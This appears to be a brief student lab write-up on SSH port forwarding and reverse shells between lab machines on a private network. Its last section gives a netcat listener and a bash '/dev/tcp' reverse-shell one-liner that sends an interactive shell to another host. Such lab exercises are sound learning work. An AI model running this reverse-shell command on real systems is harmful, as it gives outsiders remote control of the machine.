### Forward Tunnel 
On box one, I created a web server with a simple index.html file and used the command `python3 -m http.server 1234`

Then, on box two, I used the SSH command `ssh -N -L 0.0.0.0:9111:10.0.17.102:1234 three@10.0.17.102`  to create a forward tunnel 

I was able to curl to the web server using the command `curl http://127.0.0.1:9111`

### Reverse Tunnel 

To create the reverse tunnel, I first opened a listener on box two using the command `nc -nlvp 4449`

Then on box two, I used the command `bash -i >&/dev/tcp/10.0.17.77/4449` to connect to the listener. This created a shell on box two.